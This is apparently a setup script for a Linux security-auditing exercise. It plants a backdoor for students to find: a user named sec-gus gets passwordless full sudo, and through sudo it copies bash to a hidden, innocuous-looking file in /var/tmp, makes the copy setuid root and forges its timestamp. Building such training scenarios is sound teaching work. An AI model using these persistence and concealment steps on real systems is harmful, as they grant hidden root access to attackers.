set -euo pipefail
source /usr/local/lib/linuxcourse/checklib.sh
make_workspace auditing-logins
record=/var/lib/linuxcourse/security-auditing-backdoor
install -d -m 700 /var/lib/linuxcourse
if [ -f "$record" ] && [ -f /etc/sudoers.d/sec-gus ]; then exit 0; fi

pgrep -x rsyslogd >/dev/null || rsyslogd >/dev/null 2>&1
for _ in $(seq 50); do pgrep -x rsyslogd >/dev/null && break; sleep 0.1; done
sleep 0.2
getent passwd sec-gus >/dev/null || useradd -m -s /bin/bash sec-gus
printf '# sec-gus: on-call helper, full rights "for now"\nsec-gus ALL=(ALL) NOPASSWD: ALL\n' > /etc/sudoers.d/sec-gus
chmod 0440 /etc/sudoers.d/sec-gus
visudo -cq

pool=(/var/tmp/.font-cache /var/tmp/.X11-lock /var/tmp/.pulse-cookie)
path=${pool[$(( RANDOM % 3 ))]}
# sec-gus's sudo session, as sudo logs it: harmless commands, and a setuid copy of bash.
as_gus() { (cd /home/sec-gus && runuser -u sec-gus -- sudo -n "$@") >/dev/null 2>&1 || true; }
as_gus /usr/bin/id
as_gus /usr/bin/ls /root
as_gus /usr/bin/cp /bin/bash "$path"
as_gus /usr/bin/chmod 4755 "$path"
as_gus /usr/bin/touch -r /bin/bash "$path"
sleep 0.3
printf '%s\n' "$path" > "$record"
chmod 600 "$record"
